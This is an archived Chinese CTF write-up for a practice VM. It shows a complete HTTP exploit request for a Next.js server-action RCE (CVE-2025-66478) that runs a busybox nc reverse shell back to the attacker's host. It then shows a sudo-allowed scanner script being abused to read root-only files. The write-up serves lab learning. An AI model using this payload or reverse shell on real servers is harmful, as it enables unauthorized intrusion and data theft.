---
title: 群友靶机之React
author: cyl-love
blog_name: cyl 的知识库
blog_url: https://cyl-love.github.io/
source_url: https://cyl-love.github.io/posts/55978.html
published_at: '2025-12-24'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: Web 安全、CTF 与渗透测试学习笔记
license: 版权归原作者所有
content_hash: sha256:b65ae75151517b5b004f4cfd3eb99a5cc35ff33fc12bb6f6d71790446008dee4
---

> **原文标题**：群友靶机之React
> **作者 / 博客**：cyl-love（[cyl 的知识库](https://cyl-love.github.io/)）
> **原文链接**：<https://cyl-love.github.io/posts/55978.html>
> **发布日期**：2025-12-24 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

获取靶机地址：https://maze-sec.com/

QQ群：`660930334`

# 配置：

```mysql
靶机用VirtualBox制作，VMware导入可能网卡不兼容
用户:todd 密码:qq660930334
1. 启动虚拟机时按`e`键进入GRUB编辑模式
2. 修改启动参数：将`ro`改为`rw single init=/bin/bash`
3. 按Ctrl+X启动进入单用户模式
vim /etc/network/interfaces
allow-hotplug ens33
iface ens33 inet dhcp

ip link set ens33 up
dhclient ens33
reboot -f
```

# 端口扫描

![image-20251219102417313](./images/01.webp)

```
80,22,3000端口，在3000端口看到是nextjs最新的 CVE-2025-66478 rce漏洞
```

# nday

```
为了方便后期实现就反弹shell到kali上面，busybox nc 192.168.44.128 4444 -e bash
```

![image-20251219102934836](./images/02.webp)

```gdscript3
POST / HTTP/1.1
Host: 192.168.44.150:3000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/60.0.3112.113 Safari/537.36 Assetnote/1.0.0
Next-Action: x
X-Nextjs-Request-Id: b5dce965
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryx8jO2oVc6SWP3Sad
X-Nextjs-Html-Request-Id: SSTMXm7OJ_g0Ncx6jpQt9
Content-Length: 753

------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="0"

{
  "then": "$1:__proto__:then",
  "status": "resolved_model",
  "reason": -1,
  "value": "{\"then\":\"$B1337\"}",
  "_response": {
    "_prefix": "var res=process.mainModule.require('child_process').execSync('busybox nc 192.168.44.128 4444 -e bash',{'timeout':5000}).toString().trim();;throw Object.assign(new Error('NEXT_REDIRECT'), {digest:`${res}`});",
    "_chunks": "$Q2",
    "_formData": {
      "get": "$1:constructor:constructor"
    }
  }
}
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="1"

"$@0"
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="2"

[]
------WebKitFormBoundaryx8jO2oVc6SWP3Sad--
```

# 权限提升

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

![image-20251219103228733](./images/03.webp)

```
发现一个有权限的脚本扫描工具
```

```
使用-l参数可以读取本地的root.txt文件
```

```
sudo /opt/react2shell/scanner.py -l /root/root.txt -o /tmp/test/root.txt --all-results
```

![image-20251219103507416](./images/04.webp)

```
用linpeas脚本，探针发现一个可疑的二进制文件/usr/bin/check_key
```

![image-20251219104240205](./images/05.webp)

```
使用scanner.py读取Reactrootpass.txt
sudo /opt/react2shell/scanner.py -l /root/Reactrootpass.txt -t 1 -o /tmp/1.json --all-results
```

![image-20251219104410621](./images/06.webp)

# 总结

```
nday进去有用遗留的扫描工具读取本地文件，以获取敏感信息达到相应的效果
```
